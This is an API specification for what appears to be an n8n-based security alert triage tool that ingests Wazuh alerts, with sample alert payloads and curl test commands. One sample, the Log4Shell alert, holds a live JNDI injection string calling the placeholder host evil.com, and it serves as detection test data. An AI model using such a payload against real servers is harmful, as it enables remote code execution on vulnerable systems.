# SentraAI - API Specification

## Base URLs

| Environment | Base URL |
|-------------|----------|
| Local Development | `https://sentryai.local` |
| Production | `https://yourdomain.com` |

All endpoints require HTTPS. Local uses self-signed certificates.

---

## Webhook Endpoints

### 1. Wazuh Alert Ingestion

**Endpoint**: `POST /webhook/wazuh/alert`

**Content-Type**: `application/json`

**Authentication**: None (secured by network/firewall in production)

**Request Body** (Wazuh Alert Format):
```json
{
  "id": "12345",
  "timestamp": "2026-10-26T10:00:00Z",
  "rule": {
    "id": "5710",
    "level": 10,
    "description": "SSHD authentication failed",
    "groups": ["authentication_failed", "sshd"],
    "mitre": {
      "id": "T1110",
      "technique": "Brute Force",
      "tactic": "Credential Access"
    }
  },
  "agent": {
    "id": "001",
    "name": "web-server-01",
    "ip": "10.0.1.50"
  },
  "data": {
    "srcip": "203.0.113.45",
    "user": "admin",
    "dstport": 22
  },
  "full_log": "Oct 26 10:00:00 web-server-01 sshd[1234]: Failed password for admin from 203.0.113.45 port 22 ssh2",
  "location": "/var/log/auth.log"
}
```

**Response** (Success - 200):
```json
{
  "status": "accepted",
  "report_id": "INV-20261026-abc123",
  "risk_level": "High",
  "message": "Alert processed successfully"
}
```

**Response** (Error - 500):
```json
{
  "status": "error",
  "message": "Processing failed: VirusTotal API timeout",
  "node": "VirusTotal Enrichment"
}
```

---

### 2. Dashboard Data (Local)

The dashboard now builds correlation graphs **locally from investigation data** stored in localStorage. No separate API endpoint is needed.

When an alert is processed via the webhook, the workflow's **Generate Graph Data** node creates the graph structure (nodes and edges) and returns it in the webhook response. The dashboard stores this in localStorage and uses it for all graph visualizations.

This simplifies the architecture by removing the need for a separate Dashboard API workflow and n8n credential configuration.

## n8n REST API (For External Integration)

**Base**: `https://yourdomain.com/api/v1`

**Authentication**: Header `X-N8N-API-KEY: your_api_key`

### Workflows
- `GET /workflows` - List all workflows
- `GET /workflows/{id}` - Get workflow details
- `POST /workflows` - Create workflow
- `PUT /workflows/{id}` - Update workflow
- `DELETE /workflows/{id}` - Delete workflow
- `POST /workflows/{id}/activate` - Activate workflow
- `POST /workflows/{id}/deactivate` - Deactivate workflow

### Executions
- `GET /executions` - List executions (query: workflowId, status, limit)
- `GET /executions/{id}` - Get execution details
- `POST /executions/{id}/retry` - Retry failed execution

### Credentials
- `GET /credentials` - List credentials (names only, no secrets)
- `POST /credentials` - Create credential
- `DELETE /credentials/{id}` - Delete credential

---

## Sample Wazuh Alert Payloads

### SSH Brute Force (T1110)
```json
{
  "id": "ssh-1703123456",
  "timestamp": "2026-10-26T10:00:00Z",
  "rule": {
    "id": "5710",
    "level": 10,
    "description": "SSHD authentication failed",
    "groups": ["authentication_failed"],
    "mitre": {"id": "T1110", "technique": "Brute Force", "tactic": "Credential Access"}
  },
  "agent": {"id": "001", "name": "web-server-01", "ip": "10.0.1.50"},
  "data": {"srcip": "203.0.113.45", "user": "admin", "dstport": 22},
  "full_log": "Oct 26 10:00:00 web-server-01 sshd[1234]: Failed password for admin from 203.0.113.45 port 22 ssh2",
  "location": "/var/log/auth.log"
}
```

### Cobalt Strike Beacon (T1059)
```json
{
  "id": "mal-1703123457",
  "timestamp": "2026-10-26T10:05:00Z",
  "rule": {
    "id": "100002",
    "level": 12,
    "description": "Suspicious file detected - Cobalt Strike beacon",
    "groups": ["malware", "trojan"],
    "mitre": {"id": "T1059", "technique": "Command and Scripting Interpreter", "tactic": "Execution"}
  },
  "agent": {"id": "002", "name": "workstation-05", "ip": "10.0.2.10"},
  "data": {
    "srcip": "198.51.100.23",
    "user": "jdoe",
    "file_hash": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
    "file_path": "C:\\Users\\jdoe\\AppData\\Local\\Temp\\update.exe"
  },
  "full_log": "Windows Defender detected Trojan:Win32/CobaltStrike in C:\\Users\\jdoe\\AppData\\Local\\Temp\\update.exe",
  "location": "/var/log/syslog"
}
```

### Credential Phishing (T1566)
```json
{
  "id": "phish-1703123458",
  "timestamp": "2026-10-26T10:10:00Z",
  "rule": {
    "id": "100003",
    "level": 9,
    "description": "Phishing link clicked - credential harvesting",
    "groups": ["phishing", "credential_theft"],
    "mitre": {"id": "T1566", "technique": "Phishing: Spearphishing Link", "tactic": "Initial Access"}
  },
  "agent": {"id": "003", "name": "laptop-12", "ip": "10.0.3.45"},
  "data": {"srcip": "203.0.113.89", "user": "asmith", "url": "http://payroll-services-xyz.com/login", "domain": "payroll-services-xyz.com"},
  "full_log": "User asmith clicked http://payroll-services-xyz.com/login from Outlook - credential harvesting page",
  "location": "/var/log/proxy.log"
}
```

### PsExec Lateral Movement (T1021)
```json
{
  "id": "lat-1703123459",
  "timestamp": "2026-10-26T10:15:00Z",
  "rule": {
    "id": "100004",
    "level": 12,
    "description": "SMB lateral movement - PsExec execution",
    "groups": ["lateral_movement", "privilege_escalation"],
    "mitre": {"id": "T1021.002", "technique": "Remote Services: SMB/Windows Admin Shares", "tactic": "Lateral Movement"}
  },
  "agent": {"id": "004", "name": "file-server-02", "ip": "10.0.4.20"},
  "data": {"srcip": "10.0.1.50", "user": "svc_backup", "dstip": "10.0.4.20", "service": "PsExec", "process": "cmd.exe"},
  "full_log": "PsExec execution from web-server-01 (10.0.1.50) to file-server-02 (10.0.4.20) as svc_backup - suspicious service creation",
  "location": "/var/log/security.log"
}
```

### Data Exfiltration (T1041)
```json
{
  "id": "exfil-1703123460",
  "timestamp": "2026-10-26T10:20:00Z",
  "rule": {
    "id": "100005",
    "level": 13,
    "description": "Large data upload to rare destination - possible exfiltration",
    "groups": ["data_exfiltration", "anomaly"],
    "mitre": {"id": "T1041", "technique": "Exfiltration Over Command and Control Channel", "tactic": "Exfiltration"}
  },
  "agent": {"id": "005", "name": "db-server-01", "ip": "10.0.5.10"},
  "data": {"srcip": "10.0.5.10", "user": "db_admin", "dstip": "45.77.123.89", "bytes": 2147483648, "protocol": "HTTPS", "destination_asn": "AS394921"},
  "full_log": "DB server uploaded 2.1GB to 45.77.123.89 (AS394921 - bulletproof hosting) over HTTPS in 5 minutes - abnormal for this host",
  "location": "/var/log/firewall.log"
}
```

### LockBit Ransomware (T1486)
```json
{
  "id": "ransom-1703123461",
  "timestamp": "2026-10-26T10:25:00Z",
  "rule": {
    "id": "100006",
    "level": 15,
    "description": "Ransomware encryption detected - LockBit 3.0",
    "groups": ["ransomware", "impact", "encryption"],
    "mitre": {"id": "T1486", "technique": "Data Encrypted for Impact", "tactic": "Impact"}
  },
  "agent": {"id": "006", "name": "fileserver-01", "ip": "10.0.6.50"},
  "data": {"srcip": "10.0.6.50", "user": "svc_backup", "file_extension": ".lockbit", "ransom_note": "LOCKBIT_README.txt"},
  "full_log": "LockBit 3.0 ransomware encrypting files on fileserver-01 - .lockbit extension added, ransom note dropped in all directories",
  "location": "/var/log/edr.log"
}
```

### Log4Shell Exploit (T1190)
```json
{
  "id": "webexp-1703123462",
  "timestamp": "2026-10-26T10:30:00Z",
  "rule": {
    "id": "100007",
    "level": 14,
    "description": "Log4Shell exploitation attempt",
    "groups": ["exploit", "web", "rce"],
    "mitre": {"id": "T1190", "technique": "Exploit Public-Facing Application", "tactic": "Initial Access"}
  },
  "agent": {"id": "001", "name": "web-server-01", "ip": "10.0.1.50"},
  "data": {"srcip": "203.0.113.45", "user": "", "url": "http://web-server-01/api?x=${jndi:ldap://evil.com/x}"},
  "full_log": "WAF blocked Log4Shell payload in HTTP header: ${jndi:ldap://evil.com/x} from 203.0.113.45",
  "location": "/var/log/nginx/access.log"
}
```

### False Positive / Policy Violation
```json
{
  "id": "noioc-1703123463",
  "timestamp": "2026-10-26T10:35:00Z",
  "rule": {
    "id": "5711",
    "level": 3,
    "description": "Service account authentication failure",
    "groups": ["authentication_failed"],
    "mitre": {"id": "T1110.003", "technique": "Password Spraying", "tactic": "Credential Access"}
  },
  "agent": {"id": "007", "name": "monitoring-host", "ip": "10.0.5.50"},
  "data": {"srcip": "10.0.5.50", "user": "svc_monitor"},
  "full_log": "Oct 26 10:00:00 monitoring-host sshd[1234]: Failed password for svc_monitor from 10.0.5.50 port 22 ssh2",
  "location": "/var/log/auth.log"
}
```

---

## Error Codes

| Code | Meaning |
|------|---------|
| 200 | Success - Alert processed |
| 400 | Bad Request - Invalid JSON or missing fields |
| 401 | Unauthorized - Invalid API key (n8n REST API) |
| 404 | Not Found - Workflow/Execution not found |
| 429 | Too Many Requests - Rate limited |
| 500 | Internal Error - Processing failed (check execution logs) |
| 503 | Service Unavailable - n8n not ready |

---

## Rate Limits

| Endpoint | Limit |
|----------|-------|
| `/webhook/wazuh/alert` | No hard limit (depends on n8n workers) |
| `/webhook/dashboard/data` | No hard limit |
| n8n REST API | 100 req/min per IP |

**External API Limits** (configured in workflow):
- VirusTotal: 4 req/min (free tier)
- AbuseIPDB: 1000 req/day (free tier)
- OpenAI: Per your plan limits

---

## Webhook Testing with curl

```bash
# Test SSH Brute Force
curl -X POST https://sentryai.local/webhook/wazuh/alert \
  -H "Content-Type: application/json" \
  -d @- <<'EOF'
{
  "id": "ssh-test-001",
  "timestamp": "2026-10-26T10:00:00Z",
  "rule": {
    "id": "5710",
    "level": 10,
    "description": "SSHD authentication failed",
    "groups": ["authentication_failed"],
    "mitre": {"id": "T1110", "technique": "Brute Force", "tactic": "Credential Access"}
  },
  "agent": {"id": "001", "name": "web-server-01", "ip": "10.0.1.50"},
  "data": {"srcip": "203.0.113.45", "user": "admin", "dstport": 22},
  "full_log": "Oct 26 10:00:00 web-server-01 sshd[1234]: Failed password for admin from 203.0.113.45 port 22 ssh2",
  "location": "/var/log/auth.log"
}
EOF

# Test n8n REST API
curl -k -H "X-N8N-API-KEY: your_api_key" \
  https://sentryai.local/api/v1/workflows | jq .
```

---

## Integration with Wazuh

### Wazuh Configuration (ossec.conf)
```xml
<integration>
  <name>sentraai</name>
  <hook_url>https://yourdomain.com/webhook/wazuh/alert</hook_url>
  <level>7</level>
  <alert_format>json</alert_format>
</integration>
```

### Restart Wazuh Manager
```bash
systemctl restart wazuh-manager
```

### Test Integration
```bash
# Trigger test alert
/var/ossec/bin/agent_control -u 001 -r "test_alert"
# Or use logger
logger -p auth.authpriv "SSHD authentication failed from 203.0.113.45"
```